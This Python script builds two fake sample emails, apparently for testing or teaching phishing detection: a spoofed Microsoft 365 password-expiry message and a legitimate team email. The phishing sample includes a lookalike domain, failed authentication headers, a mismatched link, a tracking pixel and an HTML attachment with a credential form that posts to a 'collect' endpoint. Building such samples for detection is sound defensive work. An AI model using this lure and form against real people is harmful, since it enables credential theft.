"""Builds two FAKE sample emails. All names, domains and IPs are invented or reserved for documentation."""
import base64
from email.message import EmailMessage
from email.utils import format_datetime
from datetime import datetime, timezone

# --- phishing sample: lookalike domain, auth failures, mismatched link, HTML attachment ---
m = EmailMessage()
m["From"] = "Microsoft 365 Support <support@micr0soft-secure.com>"
m["To"] = "employee@example.org"
m["Subject"] = "Action required: your password expires in 24 hours"
m["Date"] = "Mon, 21 Dec 2026 10:02:11 +0000"
m["Message-ID"] = "<fake123@mail-relay.example.net>"
m["Reply-To"] = "helpdesk.reset@gmail.com"
m["Return-Path"] = "<bounce@mail-relay.xyz>"
m["X-Mailer"] = "PHPMailer 5.2.9"
m["Authentication-Results"] = "mx.example.org; spf=fail smtp.mailfrom=mail-relay.xyz; dkim=none; dmarc=fail header.from=micr0soft-secure.com"
m["Received"] = "from mail-relay.xyz (unknown [203.0.113.45]) by mx.example.org with ESMTP; Mon, 21 Dec 2026 10:02:15 +0000"
m.set_content("Your password expires in 24 hours. Verify now: http://micr0soft-secure.com/login")
m.add_alternative("""<html><body>
<p>Dear user,</p>
<p><b>Urgent:</b> your Microsoft 365 password will expire within 24 hours. Your account will be suspended if you do not act now.</p>
<p><a href="http://micr0soft-secure.com/login?id=88">https://portal.office.com/reset</a></p>
<p>You can also confirm your password here: <a href="http://198.51.100.7/verify">verify account</a></p>
<p>Open the attached form and sign in to keep your account.</p>
<img src="http://track.mail-relay.xyz/p.gif" width="1" height="1">
</body></html>""", subtype="html")
html_att = b"<html><body><form action='http://micr0soft-secure.com/collect'><input name=u><input type=password name=p></form></body></html>"
m.add_attachment(html_att, maintype="text", subtype="html", filename="Password_Reset_Form.html")
open("samples/phishing_sample.eml", "wb").write(m.as_bytes())

# --- legitimate sample: aligned auth, matching links, no attachment ---
g = EmailMessage()
g["From"] = "Priya Nair <priya.nair@example.org>"
g["To"] = "team@example.org"
g["Subject"] = "Weekly team meeting notes"
g["Date"] = "Mon, 21 Dec 2026 09:15:00 +0000"
g["Message-ID"] = "<notes-0042@example.org>"
g["Authentication-Results"] = "mx.example.org; spf=pass smtp.mailfrom=example.org; dkim=pass header.d=example.org; dmarc=pass header.from=example.org"
g["Received"] = "from mail.example.org (mail.example.org [192.0.2.25]) by mx.example.org with ESMTPS; Mon, 21 Dec 2026 09:15:02 +0000"
g.set_content("Hi all,\n\nNotes from today's meeting are on the team wiki: https://wiki.example.org/team/notes\n\nThanks,\nPriya")
open("samples/legit_sample.eml", "wb").write(g.as_bytes())
print("samples written")
